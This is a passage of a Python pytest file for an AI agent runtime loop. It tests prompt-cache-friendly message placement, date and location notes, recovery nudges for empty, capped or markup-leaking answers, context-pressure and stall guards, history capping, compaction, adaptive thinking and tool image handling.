    assert _display_name("john_doe") == "John"         # normal path unchanged
    qr = QuickReply.__new__(QuickReply)
    qr.rules = [(re.compile(r"^hi$", re.IGNORECASE), ["Hi {name}!"])]
    assert qr.match("hi", "___") == "Hi ___!"


# ---- batch 5: cache-friendly prefix, context-pressure guard, liveness ----

def test_volatile_notes_trail_stable_system_prefix():
    # Workspace, named-skill and datetime notes must NOT live in messages[0]:
    # their run/chat-specific values would break the server prompt cache.
    rt, seen = _runtime(_Registry([]), [_final("ok")])
    rt.skill_catalog = "SKILLCATALOG"
    asyncio.run(rt.run("hi", extra_system="EXTRASYS",
                       work_root="/tmp/wk"))
    msgs = seen[0]
    sysmsg = msgs[0]["content"]
    assert "SKILLCATALOG" in sysmsg
    for marker in ("Current date/time", "EXTRASYS", "Your workspace"):
        assert marker not in sysmsg, marker
    tail = "\n".join(str(m.get("content") or "") for m in msgs[1:])
    assert "EXTRASYS" in tail and "Your workspace" in tail
    # Env-manager doctrine: the model must never improvise `.venv/bin/pip`.
    assert "uv pip install --python" in tail
    assert ".venv/bin/pip" in tail            # named as the thing NOT to do
    uidx = next(i for i, m in enumerate(msgs)
                if m == {"role": "user", "content": "hi"})
    note = msgs[uidx - 1]
    assert note["role"] == "system"
    assert "Current date/time" in note["content"]


def test_child_run_id_and_caveman_stay_out_of_static_prefix():
    rt, seen = _runtime(_Registry([]), [_final("ok"), _final("ok")])
    rt.config["caveman"] = {"enabled": True, "reasoning": True}
    root = tempfile.mkdtemp()
    for rid in ("child-one", "child-two"):
        asyncio.run(rt.run("work", depth=1, work_root=root, run_id=rid))
        msgs = seen[-1]
        assert msgs[0]["content"].startswith("test\n")
        assert rid not in msgs[0]["content"]
        workspace = next(m for m in msgs if "Your workspace" in
                         str(m.get("content") or ""))
        assert rid in workspace["content"]
        caveman = next(m for m in msgs if "Caveman reasoning" in
                       str(m.get("content") or ""))
        assert caveman["role"] == "system" and msgs.index(caveman) > 0
    assert seen[0][0] == seen[1][0]


def test_datetime_note_stresses_current_year():
    # Flagged run: the model searched for last year's prices from stale
    # training data. The note must name the current year explicitly.
    import datetime as _dtm
    rt, seen = _runtime(_Registry([]), [_final("ok")])
    asyncio.run(rt.run("hi"))
    note = [m for m in seen[0]
            if m["role"] == "system" and "Current date/time" in m["content"]]
    assert len(note) == 1
    assert "training data is OLDER" in note[0]["content"]
    assert f"current year ({_dtm.datetime.now().year})" in note[0]["content"]


def test_disabled_skills_hidden_and_refused():
    """Eval A/B variants (same brain ± one skill): run_overrides
    disabled_skills removes the skill from the system-prompt catalog AND
    makes skill.load refuse it — the exclusion is enforced, not advisory."""
    from runtime.skills import render_catalog
    from tools.skill.load import SkillLoad
    rt, seen = _runtime(
        _Registry(["skill.load"], real={"skill.load": SkillLoad()}),
        [_tc("skill.load", json.dumps({"name": "secret-skill"})),
         _final("done")])
    rt.skills = {"secret-skill": {"name": "secret-skill",
                                  "description": "SECRET DESC"},
                 "public-skill": {"name": "public-skill",
                                  "description": "PUBLIC DESC"}}
    rt.skill_catalog = render_catalog(rt.skills)
    out = asyncio.run(rt.run(
        "hi", run_overrides={"disabled_skills": ["secret-skill"]}))
    assert out["status"] == "ok"
    sysmsg = seen[0][0]["content"]
    assert "public-skill" in sysmsg
    assert "secret-skill" not in sysmsg
    tool_msgs = [m.get("content") or "" for msgs in seen for m in msgs
                 if m.get("role") == "tool"]
    assert any("not available in this run" in c for c in tool_msgs)


def test_location_config_injected_in_system_prompt():
    rt, seen = _runtime(_Registry([]), [_final("ok")])
    _cfg(rt, orchestrator={"location": "Zürich, Switzerland"})
    asyncio.run(rt.run("hi"))
    sysmsg = seen[0][0]["content"]
    assert "User location: Zürich, Switzerland" in sysmsg
    assert "assume this for local, travel" in sysmsg


def test_location_unset_tells_model_to_ask():
    rt, seen = _runtime(_Registry([]), [_final("ok")])
    asyncio.run(rt.run("hi"))
    sysmsg = seen[0][0]["content"]
    assert "User location: unknown" in sysmsg
    assert "ask the user before searching" in sysmsg


def test_run_overrides_timezone_beats_config():
    # The account-page timezone (per user, server-side) reaches the loop via
    # run_overrides and must win over orchestrator.timezone from runtime.yaml.
    rt, seen = _runtime(_Registry([]), [_final("ok")])
    _cfg(rt, orchestrator={"timezone": "UTC"})

    def note(msgs):
        return next(m["content"] for m in msgs
                    if m["role"] == "system" and "Current date/time" in m["content"])

    asyncio.run(rt.run("hi", run_overrides={"timezone": "Asia/Tokyo"}))
    assert "JST" in note(seen[0])
    seen.clear()
    asyncio.run(rt.run("hi", run_overrides={"timezone": None}))
    assert "UTC" in note(seen[0])


def test_context_pressure_injects_one_wrap_up_nudge():
    rt, seen = _runtime(_Registry(["fs.read"]), [])
    _cfg(rt, orchestrator={"context_tokens": 1000})
    turns = [_tc("fs.read", "{}"), _tc("fs.read", "{}"), _final("wrapped")]

    async def fake(messages, tools_schema, model=None, think=True, sampling=None):
        seen.append(messages)
        return {"message": turns.pop(0),
                "usage": {"prompt_tokens": 850, "completion_tokens": 10}}  # 85% full
    rt._model_turn = fake
    out = asyncio.run(rt.run("work"))
    assert out["status"] == "ok"
    for turn_msgs in (seen[1], seen[2]):           # fired before turn 2 …
        nudges = [m for m in turn_msgs if m.get("role") == "system"
                  and "CONTEXT NOTICE" in (m.get("content") or "")]
        assert len(nudges) == 1                    # … and exactly once (one-shot)


def test_empty_capped_turn_gets_one_nudge():
    """A turn cut at the completion cap DURING REASONING (finish 'length',
    empty content — thinking ate the whole budget; tb-regex-log ended 'ok'
    with an empty answer after 8192 pure-thinking tokens) gets ONE
    brief-reply nudge with thinking OFF instead of an empty final answer."""
    rt, seen = _runtime(_Registry([]), [])
    thinks = []
    turns = [({"role": "assistant", "content": None}, "length"),
             ({"role": "assistant", "content": "the answer"}, "stop")]

    async def fake(messages, tools_schema, model=None, think=True, sampling=None):
        seen.append(messages)
        thinks.append(think)
        m, fr = turns.pop(0)
        return {"message": m, "usage": {"completion_tokens": 8192},
                "finish_reason": fr}
    rt._model_turn = fake
    out = asyncio.run(rt.run("q"))
    assert out["status"] == "ok" and out["answer"] == "the answer"
    assert thinks == [True, False]
    nudges = [m for m in seen[1]
              if "cut off at the completion-token cap" in (m.get("content") or "")]
    assert len(nudges) == 1


def test_empty_capped_turn_nudges_only_once():
    """If the model returns empty-at-cap AGAIN after the nudge, the run ends
    rather than nudging forever."""
    rt, seen = _runtime(_Registry([]), [])
    turns = [({"role": "assistant", "content": None}, "length"),
             ({"role": "assistant", "content": None}, "length")]

    async def fake(messages, tools_schema, model=None, think=True, sampling=None):
        seen.append(messages)
        m, fr = turns.pop(0)
        return {"message": m, "usage": {}, "finish_reason": fr}
    rt._model_turn = fake
    out = asyncio.run(rt.run("q"))
    assert out["answer"] == ""
    # The nudge went out after turn 1 …
    assert any("cut off at the completion-token cap" in (m.get("content") or "")
               for m in seen[1])
    # … but turn 2's empty-at-cap reply ended the run — no third turn.
    assert len(seen) == 2


def test_empty_capped_turn_rearms_after_tool_work_without_burning_verify(tmp_path):
    """Tool work starts a new answer sequence: a later reasoning cap gets its
    own recovery nudge instead of consuming a verifier attempt (live:
    tb-huarong-dao-solver exhausted all checks on empty capped turns)."""
    from tools.fs.ops import FsRead
    (tmp_path / "a.txt").write_text("a")
    rt, _ = _runtime(_Registry([], real={"fs.read": FsRead()}), [])
    turns = [
        ({"role": "assistant", "content": None}, "length"),
        (_tc("fs.read", json.dumps({"path": "a.txt"})), "stop"),
        ({"role": "assistant", "content": None}, "length"),
        (_final("done"), "stop"),
    ]

    async def fake(messages, tools_schema, model=None, think=True, sampling=None):
        m, fr = turns.pop(0)
        return {"message": m, "usage": {}, "finish_reason": fr}

    verified = []

    async def hook(answer):
        verified.append(answer)
        return True, "green"

    events = []

    async def capture(event):
        events.append(event)

    rt._model_turn = fake
    out = asyncio.run(rt.run("solve it", work_root=str(tmp_path), on_event=capture,
                             verify={"hook": hook, "command": "eval:test"}))
    assert out["status"] == "ok" and out["answer"] == "done"
    assert verified == ["done"]
    assert sum(e["type"] == "model_turn_capped" for e in events) == 2


def test_capped_empty_turn_skips_verify_but_finishes_unverified():
    """Consecutive caps or cap-guard ablation must not run the verifier, but
    a pending verification still prevents a misleading status='ok' exit."""
    for guards_off, turn_count in (([], 2), (["cap"], 1)):
        rt, _ = _runtime(_Registry([]), [])
        turns = [({"role": "assistant", "content": None}, "length")
                 for _ in range(turn_count)]

        async def fake(messages, tools_schema, model=None, think=True, sampling=None):
            return {"message": turns.pop(0)[0], "usage": {}, "finish_reason": "length"}

        verified = []

        async def hook(answer):
            verified.append(answer)
            return False, "not ready"

        rt._model_turn = fake
        out = asyncio.run(rt.run("solve it", guards_off=guards_off,
                                 verify={"hook": hook, "max_checks": 1}))
        assert out["status"] == "unverified" and out["answer"] == ""
        assert out["verified"] is False
        assert verified == []


def test_cap_nudge_replays_reasoning_tail():
    """The cap nudge replays the tail of the cut chain-of-thought so the model
    CONTINUES from where it broke off instead of re-deriving the same chain
    on the retry (and capping again)."""
    rt, seen = _runtime(_Registry([]), [])
    turns = [({"role": "assistant", "content": None}, "length",
              "…and therefore the fifth rule alphabetically is"),
             ({"role": "assistant", "content": "the answer"}, "stop", "")]

    async def fake(messages, tools_schema, model=None, think=True, sampling=None):
        seen.append(messages)
        m, fr, tail = turns.pop(0)
        out = {"message": m, "usage": {}, "finish_reason": fr}
        if tail:
            out["reasoning_tail"] = tail
        return out
    rt._model_turn = fake
    out = asyncio.run(rt.run("q"))
    assert out["answer"] == "the answer"
    nudge = [m for m in seen[1]
             if "cut off at the completion-token cap" in (m.get("content") or "")]
    assert len(nudge) == 1
    assert "fifth rule alphabetically" in nudge[0]["content"]
    assert "Do not restart" in nudge[0]["content"]


def test_cap_nudge_on_compute_without_tools_requests_code_check():
    """On a compute/puzzle prompt (just_reply_armed) with zero tools called,
    a Turn-1 reasoning cap-out must steer the model to code.check instead of
    forbidding tool calls (live: gaia-e142056d burned 16k tokens before coding)."""
    rt, seen = _runtime(_Registry([]), [])
    thinks = []
    turns = [({"role": "assistant", "content": None}, "length",
              "trying to enumerate placements in my head"),
             ({"role": "assistant", "content": "still guessing 12000"}, "stop", ""),
             ({"role": "assistant", "content": "no tool applies — 16000"}, "stop", "")]

    async def fake(messages, tools_schema, model=None, think=True, sampling=None):
        seen.append(messages)
        thinks.append(think)
        m, fr, tail = turns.pop(0)
        out = {"message": m, "usage": {"completion_tokens": 8192},
               "finish_reason": fr}
        if tail:
            out["reasoning_tail"] = tail
        return out

    rt._model_turn = fake
    out = asyncio.run(rt.run("How many ways can 30 coins be placed in 3 boxes?"))
    assert out["status"] == "ok"
    assert thinks[:2] == [True, False]
    nudge = [m for m in seen[1]
             if "cut off at the completion-token cap" in (m.get("content") or "")]
    assert len(nudge) == 1
    assert "code.check" in nudge[0]["content"]
    assert "no tool calls" not in nudge[0]["content"]
    assert "Do not re-derive in prose" in nudge[0]["content"]


def test_just_reply_nudge_names_code_check_and_exact_assertion():
    """JustReplyGuard points the brain at code.check (its open code lane, not
    closed code.run) and asks to assert the exact final answer."""
    rt, seen = _runtime(_Registry([]), [])
    turns = [({"role": "assistant", "content": "probably 42"}, "stop"),
             ({"role": "assistant", "content": "stable common knowledge: 42"}, "stop")]

    async def fake(messages, tools_schema, model=None, think=True, sampling=None):
        seen.append(messages)
        m, fr = turns.pop(0)
        return {"message": m, "usage": {}, "finish_reason": fr}

    rt._model_turn = fake
    out = asyncio.run(rt.run("How many letters are in this block?"))
    assert out["status"] == "ok"
    nudge = [m for m in seen[1]
             if "Just-reply check:" in (m.get("content") or "")]
    assert len(nudge) == 1
    assert "code.check" in nudge[0]["content"]
    assert "code.run" not in nudge[0]["content"]
    assert "exact final answer" in nudge[0]["content"]


def test_truncated_nonempty_answer_gets_one_restate_nudge():
    """A NON-empty answer cut mid-sentence at the completion cap (the new
    signature with reasoning_budget_tokens on: visible rambling instead of
    an empty turn — live: gaia-50ad0280, 8192 tokens truncated mid-word, no
    FINAL ANSWER) gets ONE concise-restate nudge instead of being accepted
    as the final answer."""
    rt, seen = _runtime(_Registry([]), [])
    turns = [({"role": "assistant", "content": "Well, let me think about this at great length and"}, "length"),
             ({"role": "assistant", "content": "the answer"}, "stop")]

    async def fake(messages, tools_schema, model=None, think=True, sampling=None):
        seen.append(messages)
        m, fr = turns.pop(0)
        return {"message": m, "usage": {"completion_tokens": 8192},
                "finish_reason": fr}
    rt._model_turn = fake
    out = asyncio.run(rt.run("q"))
    assert out["status"] == "ok" and out["answer"] == "the answer"
    nudges = [m for m in seen[1]
              if "cut off at the completion-token cap mid-sentence"
              in (m.get("content") or "")]
    assert len(nudges) == 1


def test_truncated_nonempty_answer_nudges_only_once():
    """A second cap-truncated reply is accepted as-is (no nudge loop)."""
    rt, seen = _runtime(_Registry([]), [])
    turns = [({"role": "assistant", "content": "rambling and"}, "length"),
             ({"role": "assistant", "content": "still rambling and"}, "length")]

    async def fake(messages, tools_schema, model=None, think=True, sampling=None):
        seen.append(messages)
        m, fr = turns.pop(0)
        return {"message": m, "usage": {}, "finish_reason": fr}
    rt._model_turn = fake
    out = asyncio.run(rt.run("q"))
    assert out["answer"] == "still rambling and"
    assert len(seen) == 2


def test_wrap_up_includes_findings_digest(tmp_path):
    """The tools-off wrap-up turn carries the run's recent tool findings, so
    the model answers FROM the work instead of declaring it can't call tools
    (live: gaia-65afbc8a wasted its only wrap-up turn on exactly that)."""
    rd = json.dumps({"path": "a.txt"})
    script = [_tc("fs.read", rd)] * 8 + [_final("wrapped up with what I have")]
    rt, seen, schemas = _stubborn_runtime(tmp_path, script, max_rejections=6)
    out = asyncio.run(rt.run("stubborn", work_root=str(tmp_path)))
    assert out["status"] == "ok"
    guards = [m for m in seen[-1] if m.get("role") == "system"
              and "LOOP GUARD" in (m.get("content") or "")]
    assert guards and "most recent findings" in guards[-1]["content"]
    assert "fs.read" in guards[-1]["content"]
    assert "best-effort" in guards[-1]["content"]


def test_empty_final_answer_gets_one_nudge():
    """A run ending with an EMPTY answer at finish 'stop' (thinking-only turn
    that stopped cleanly — 12 live eval failures ended 'ok' with answer ""
    after successful tool calls) gets ONE restate nudge instead of being
    accepted as-is."""
    rt, seen = _runtime(_Registry([]), [])
    turns = [({"role": "assistant", "content": ""}, "stop"),
             ({"role": "assistant", "content": "the answer"}, "stop")]

    async def fake(messages, tools_schema, model=None, think=True, sampling=None):
        seen.append(messages)
        m, fr = turns.pop(0)
        return {"message": m, "usage": {}, "finish_reason": fr}
    rt._model_turn = fake
    out = asyncio.run(rt.run("q"))
    assert out["status"] == "ok" and out["answer"] == "the answer"
    nudges = [m for m in seen[1]
              if "contained no answer text" in (m.get("content") or "")]
    assert len(nudges) == 1


def test_empty_final_answer_nudges_only_once():
    """If the model returns empty AGAIN after the nudge, the run ends rather
    than nudging forever."""
    rt, seen = _runtime(_Registry([]), [])
    turns = [({"role": "assistant", "content": ""}, "stop"),
             ({"role": "assistant", "content": "  "}, "stop")]

    async def fake(messages, tools_schema, model=None, think=True, sampling=None):
        seen.append(messages)
        m, fr = turns.pop(0)
        return {"message": m, "usage": {}, "finish_reason": fr}
    rt._model_turn = fake
    out = asyncio.run(rt.run("q"))
    assert out["answer"] == "  "
    # The nudge went out after turn 1 …
    assert any("contained no answer text" in (m.get("content") or "")
               for m in seen[1])
    # … but turn 2's empty reply ended the run — no third turn.
    assert len(seen) == 2


def test_empty_final_reasoning_budget_retries_without_thinking():
    """Empty turn at finish 'stop' with completion_tokens AT the reasoning
    budget (live: gaia-4b6bb5f7 — two turns burned exactly 4097 = 4096+1
    tokens on thinking, zero content): the think block ate the turn, and a
    same-setup retry deterministically reproduces it — so the retry runs
    think=False with a budget-specific message."""
    rt, seen = _runtime(_Registry([]), [])
    rt.config["orchestrator"]["reasoning_budget_tokens"] = 4096
    calls = []
    turns = [({"role": "assistant", "content": ""}, "stop", 4097),
             ({"role": "assistant", "content": "the answer"}, "stop", 50)]

    async def fake(messages, tools_schema, model=None, think=True, sampling=None):
        calls.append(think)
        seen.append(messages)
        m, fr, ct = turns.pop(0)
        return {"message": m, "usage": {"completion_tokens": ct},
                "finish_reason": fr}
    rt._model_turn = fake
    out = asyncio.run(rt.run("q"))
    assert out["status"] == "ok" and out["answer"] == "the answer"
    assert calls[1] is False                     # retry ran without thinking
    assert any("reasoning budget" in (m.get("content") or "")
               for m in seen[1] if isinstance(m.get("content"), str))


def test_empty_final_below_budget_keeps_plain_nudge():
    """An empty turn NOT explained by the reasoning budget gets the plain
    restate nudge and keeps thinking on."""
    rt, seen = _runtime(_Registry([]), [])
    rt.config["orchestrator"]["reasoning_budget_tokens"] = 4096
    calls = []
    turns = [({"role": "assistant", "content": ""}, "stop", 200),
             ({"role": "assistant", "content": "the answer"}, "stop", 50)]

    async def fake(messages, tools_schema, model=None, think=True, sampling=None):
        calls.append(think)
        seen.append(messages)
        m, fr, ct = turns.pop(0)
        return {"message": m, "usage": {"completion_tokens": ct},
                "finish_reason": fr}
    rt._model_turn = fake
    out = asyncio.run(rt.run("q"))
    assert out["answer"] == "the answer"
    assert calls[1] is True
    assert any("contained no answer text" in (m.get("content") or "")
               for m in seen[1])


def test_markup_leak_final_answer_gets_one_nudge():
    """A final answer that is ESSENTIALLY leaked tool-call markup (template
    artifacts that survived parsing — live: gaia-cca530fc ended 'ok' with
    '</ifm|tool_call>' as the whole answer) is non-empty, so the empty-final
    bounce never fired. It now gets one plain-text restate nudge."""
    rt, seen = _runtime(_Registry([]), [])
    turns = [({"role": "assistant", "content": "</ifm|tool_call>\n</ifm|tool_calls>"}, "stop"),
             ({"role": "assistant", "content": "the real answer"}, "stop")]

    async def fake(messages, tools_schema, model=None, think=True, sampling=None):
        seen.append(messages)
        m, fr = turns.pop(0)
        return {"message": m, "usage": {}, "finish_reason": fr}
    rt._model_turn = fake
    out = asyncio.run(rt.run("q"))
    assert out["status"] == "ok" and out["answer"] == "the real answer"
    nudges = [m for m in seen[1]
              if "leaked tool-call markup" in (m.get("content") or "")]
    assert len(nudges) == 1


def test_markup_leak_spares_prose_about_markup():
    """Prose that merely DISCUSSES the markers (chat-template work does) is
    not a leak — the bounce must not fire."""
    rt, seen = _runtime(_Registry([]), [])
    long_prose = ("The template emits <tool_call> blocks like this: "
                  "<tool_call>{...}</tool_call> and closes with "
                  "</ifm|tool_calls>. " + "Explanation text. " * 8)
    turns = [({"role": "assistant", "content": long_prose}, "stop")]

    async def fake(messages, tools_schema, model=None, think=True, sampling=None):
        seen.append(messages)
        m, fr = turns.pop(0)
        return {"message": m, "usage": {}, "finish_reason": fr}
    rt._model_turn = fake
    out = asyncio.run(rt.run("q"))
    assert out["status"] == "ok" and out["answer"] == long_prose
    assert len(seen) == 1                    # accepted as-is, no bounce


def test_markup_leak_nudges_only_once():
    """Markup again after the nudge ends the run — no nudge loop."""
    rt, seen = _runtime(_Registry([]), [])
    turns = [({"role": "assistant", "content": "</ifm|tool_call>"}, "stop"),
             ({"role": "assistant", "content": "<tool_call></tool_call>"}, "stop")]

    async def fake(messages, tools_schema, model=None, think=True, sampling=None):
        seen.append(messages)
        m, fr = turns.pop(0)
        return {"message": m, "usage": {}, "finish_reason": fr}
    rt._model_turn = fake
    out = asyncio.run(rt.run("q"))
    assert out["answer"] == "<tool_call></tool_call>"
    assert len(seen) == 2


def test_context_guard_disabled_without_context_tokens():
    rt, seen = _runtime(_Registry(["fs.read"]), [])
    _cfg(rt, budgets={"max_total_tokens": 10**12})   # keep the huge usage affordable
    turns = [_tc("fs.read", "{}"), _final("done")]

    async def fake(messages, tools_schema, model=None, think=True, sampling=None):
        seen.append(messages)
        return {"message": turns.pop(0),
                "usage": {"prompt_tokens": 10**9, "completion_tokens": 10}}
    rt._model_turn = fake
    out = asyncio.run(rt.run("work"))
    assert out["status"] == "ok"
    assert all("CONTEXT NOTICE" not in (m.get("content") or "")
               for m in seen[1])


class _KeepAliveStream:
    """Keepalive comments + role-only deltas every 10ms: alive on the wire,
    never generating content — the zombie-behind-a-chatty-proxy case."""
    status_code = 200

    async def __aenter__(self): return self
    async def __aexit__(self, *exc): return False

    async def aiter_lines(self):
        while True:
            await asyncio.sleep(0.01)
            yield ": keep-alive"
            yield 'data: {"choices":[{"delta":{"role":"assistant"}}]}'


class _KeepAliveClient:
    def __init__(self, timeout=None): pass
    async def __aenter__(self): return self
    async def __aexit__(self, *exc): return False
    def stream(self, *a, **k): return _KeepAliveStream()


def test_keepalive_traffic_does_not_reset_stall_watchdog(monkeypatch):
    monkeypatch.setenv("LITELLM_MASTER_KEY", "k")
    monkeypatch.setattr("runtime.model_client.httpx.AsyncClient", _KeepAliveClient)
    rt, _ = _runtime(_Registry([]), [])
    _cfg(rt, budgets={"stall_s": 0.05})
    out = asyncio.run(rt.run("hi", stream=True))
    assert out["status"] == "stalled"
    assert "no completion content" in out["error"]


def test_spawned_children_run_streamed_for_stall_coverage():
    # The streaming path carries the stall watchdog; the non-streaming one has
    # only the coarse total turn timeout — children must therefore stream.
    captured = {}

    async def child(msg, **kw):
        captured.update(kw)
        return {"status": "ok", "answer": "kid done", "run_id": "sub",
                "budget": {"cost_usd": 0.0, "tokens": {"prompt": 0, "completion": 0}}}

    rt, _ = _spawn_rt([_tc("agent.spawn", json.dumps({"task": "subtask"})),
                       _final("parent done")], child)
    out = asyncio.run(rt.run("delegate this"))
    assert out["status"] == "ok"
    assert captured.get("stream") is True


# ---- batch 6: history cap, batched compaction ----

def test_history_capped_server_side_and_starts_on_user_turn():
    rt, seen = _runtime(_Registry([]), [_final("ok")])
    _cfg(rt, orchestrator={"max_history_messages": 3})
    hist = [{"role": "user", "content": "u1"}, {"role": "assistant", "content": "a1"},
            {"role": "user", "content": "u2"}, {"role": "assistant", "content": "a2"},
            {"role": "user", "content": "u3"}, {"role": "assistant", "content": "a3"}]
    out = asyncio.run(rt.run("current question", history=hist))
    assert out["status"] == "ok"
    msgs = seen[0]
    # cap to last 3 ([a2, u3, a3]) then drop the leading assistant turn.
    assert msgs[0]["role"] == "system"
    assert [(m["role"], m["content"]) for m in msgs[1:3]] == [
        ("user", "u3"), ("assistant", "a3")]
    # the datetime note rides between the replayed history and the new turn
    assert msgs[3]["role"] == "system" and "Current date/time" in msgs[3]["content"]
    assert msgs[4] == {"role": "user", "content": "current question"}


def test_history_cap_zero_replays_everything():
    rt, seen = _runtime(_Registry([]), [_final("ok")])
    hist = [{"role": "user", "content": f"u{i}"} for i in range(10)]
    asyncio.run(rt.run("now", history=hist))
    msgs = seen[0]
    assert msgs[0]["role"] == "system"
    assert [m["content"] for m in msgs[1:11]] == [f"u{i}" for i in range(10)]
    assert msgs[11]["role"] == "system"              # datetime note
    assert msgs[12] == {"role": "user", "content": "now"}


def test_compaction_every_n_batches_prefix_breaks():
    class _BigTool(_StubTool):
        async def execute(self, args, ctx):
            return ToolResult(status="ok", result="x" * 500)

    rt, _ = _runtime(
        _Registry([], real={"big.tool": _BigTool("big.tool")}), [])
    rt.config = {**rt.config,
                 "compaction": {"enabled": True, "every": 2,
                                "max_result_chars": 10, "keep_last": 0}}
    turns = [_tc("big.tool", "{}"), _tc("big.tool", "{}"),
             _tc("big.tool", "{}"), _final("done")]
    snaps = []

    async def fake(messages, tools_schema, model=None, think=True, sampling=None):
        # Snapshot: the loop mutates the message dicts in place, so storing
        # the live list would show the FINAL state in every "turn".
        snaps.append([dict(m) for m in messages])
        return {"message": turns.pop(0), "usage": {}}
    rt._model_turn = fake
    out = asyncio.run(rt.run("work"))
    assert out["status"] == "ok"

    def tool_msgs(msgs):
        return [m for m in msgs if m.get("role") == "tool"]

    # Compaction ran on iteration 2: first result stubbed before model turn 2.
    assert "__compacted__" in tool_msgs(snaps[1])[0]["content"]
    # …but iteration 3 was SKIPPED: the second result is still full-size there.
    assert "__compacted__" in tool_msgs(snaps[2])[0]["content"]
    assert "__compacted__" not in tool_msgs(snaps[2])[1]["content"]
    # Iteration 4 runs the pass again: now the second result is stubbed too.
    assert "__compacted__" in tool_msgs(snaps[3])[1]["content"]


# ---- adaptive thinking: trivial runs skip chain-of-thought ----

_SEL_AUTO = {"mode": "auto", "core_namespaces": [],
             "keyword_namespaces": {"code": ["code", "fix", "bug"]}}


def _think_rt(orch_extra):
    """Runtime with an auto-mode selector; records the `think` kwarg of each
    model turn. Script: one final answer, no tool calls."""
    rt, _ = _runtime(_Registry(["fs.read"]), [_final("ok")])
    rt.config["orchestrator"] = {**rt.config["orchestrator"], **orch_extra}
    rt.config["tool_selection"] = dict(_SEL_AUTO)
    rt.selector = ToolSelector(rt.registry, rt.config)
    thinks = []
    orig = rt._model_turn

    async def rec(messages, tools_schema, model=None, think=True, sampling=None):
        thinks.append(think)
        return await orig(messages, tools_schema, model=model, think=think,
                          sampling=sampling)
    rt._model_turn = rec
    return rt, thinks


def test_adaptive_thinking_trivial_run_disables_think():
    rt, thinks = _think_rt({"adaptive_thinking": True})
    out = asyncio.run(rt.run("hello there"))
    assert out["status"] == "ok" and thinks == [False]


def test_adaptive_thinking_keyword_run_keeps_think():
    rt, thinks = _think_rt({"adaptive_thinking": True})
    out = asyncio.run(rt.run("read the code and fix the bug in main.py"))
    assert out["status"] == "ok" and thinks == [True]


def test_adaptive_thinking_long_run_keeps_think():
    rt, thinks = _think_rt({"adaptive_thinking": True})
    msg = "please explain in detail how the prompt cache interacts with " * 3
    out = asyncio.run(rt.run(msg))            # >20 words, no keywords
    assert out["status"] == "ok" and thinks == [True]


def test_adaptive_thinking_disabled_by_default():
    rt, thinks = _think_rt({})                # flag absent -> feature off
    out = asyncio.run(rt.run("hello there"))
    assert out["status"] == "ok" and thinks == [True]


# ---- tool image payloads: shown to the model as image blocks ----

class _ImgTool(_StubTool):
    async def execute(self, args, ctx):
        from runtime.tool_base import ToolResult
        return ToolResult(status="ok", result={"ok": True},
                          images=["data:image/png;base64,AAAA"])


def _img_rt():
    return _runtime(_Registry([], real={"browser.screenshot": _ImgTool("browser.screenshot")}),
                    [_tc("browser.screenshot", "{}"), _final("looked")])


def test_tool_image_appended_when_vision_on():
    rt, seen = _img_rt()
    rt.vision_enabled = True
    out = asyncio.run(rt.run("look at this page"))
    assert out["status"] == "ok"
    msgs = seen[-1]          # the fixture's seen holds the live list (mutated per turn)
    img_msgs = [m for m in msgs if isinstance(m.get("content"), list)
                and any(b.get("type") == "image_url" for b in m["content"])]
    assert len(img_msgs) == 1 and img_msgs[0]["role"] == "user"
    assert img_msgs[0]["content"][0]["text"].startswith("Image output from browser.screenshot")


def test_tool_image_dropped_when_vision_off():
    rt, seen = _img_rt()     # the fixture sets vision_enabled False
    out = asyncio.run(rt.run("look at this page"))
    assert out["status"] == "ok"
    assert not [m for m in seen[-1] if isinstance(m.get("content"), list)
                and any(b.get("type") == "image_url" for b in m["content"])]
    # a text marker replaces the drop, so a blind model knows an image existed
    assert any("no vision" in str(m.get("content")) for m in seen[-1])


def test_tool_image_per_run_vision_override():
    """A child run on a text-only specialist passes vision=False — image
    blocks must not reach it even though the brain has vision (live: gaia
    image delegations hard-errored the radiance specialist, 2026-10-22)."""
    rt, seen = _img_rt()
    rt.vision_enabled = True
    out = asyncio.run(rt.run("look at this page", vision=False))
    assert out["status"] == "ok"
    assert not [m for m in seen[-1] if isinstance(m.get("content"), list)
                and any(b.get("type") == "image_url" for b in m["content"])]
    assert any("no vision" in str(m.get("content")) for m in seen[-1])
    # and the default (vision=None) still follows the brain flag
    rt2, seen2 = _img_rt()
    rt2.vision_enabled = True
    out2 = asyncio.run(rt2.run("look at this page"))
    assert out2["status"] == "ok"
    assert any(isinstance(m.get("content"), list)
               and any(b.get("type") == "image_url" for b in m["content"])
               for m in seen2[-1])


# ---- run_finish ctx-meter payload ---------------------------------------------

def test_run_finish_reports_first_turn_prompt_tokens():
    """The UI ctx meter calibrates from the FIRST model turn's real prompt fill
    (system+tools+history+message — what /compact shrinks); later turns carry
    the run's own tool noise and must not move the reported number."""
    rt, _ = _runtime(_Registry(["fs.read"]), [])
    _cfg(rt, orchestrator={"context_tokens": 262144})
    prompts = iter([1000, 2600])
    turns = [_tc("fs.read", "{}"), _final("done")]

    async def fake(messages, tools_schema, model=None, think=True, sampling=None):
        return {"message": turns.pop(0),
                "usage": {"prompt_tokens": next(prompts), "completion_tokens": 5}}
    rt._model_turn = fake
    events = []

    async def on_event(ev):
        events.append(ev)

    out = asyncio.run(rt.run("x", on_event=on_event))
    assert out["status"] == "ok"
    fin = [e for e in events if e["type"] == "run_finish"][0]["data"]
    assert fin["prompt_tokens"] == 1000               # FIRST turn, not the last
    assert fin["context_tokens"] == 262144


def test_run_finish_prompt_tokens_window_unset_is_none():
    rt, _ = _runtime(_Registry([]), [_final("hi")])

    async def fake(messages, tools_schema, model=None, think=True, sampling=None):
        return {"message": _final("hi"), "usage": {"prompt_tokens": 42}}
    rt._model_turn = fake
    events = []

    async def on_event(ev):
        events.append(ev)

    asyncio.run(rt.run("x", on_event=on_event))
    fin = [e for e in events if e["type"] == "run_finish"][0]["data"]
    assert fin["prompt_tokens"] == 42
    assert fin["context_tokens"] is None              # no window -> no % shown


# ---- reasoning_content: server-parsed thinking reaches the UI ---------------

def test_streaming_reasoning_content_forwarded_as_reasoning_scope(monkeypatch):
    """llama.cpp splits the template-prefilled <think> block out of content and
    streams it as delta.reasoning_content (LiteLLM passes the field through).
    The loop must forward those deltas as reasoning-scope token events (the
    UI's thinking view) and keep them out of the assembled answer."""
    monkeypatch.setenv("LITELLM_MASTER_KEY", "k")
    lines = [
        'data: {"choices":[{"delta":{"reasoning_content":"Let me "}}]}',
        'data: {"choices":[{"delta":{"reasoning_content":"think."}}]}',
        'data: {"choices":[{"delta":{"content":"The answer is 42."}}]}',
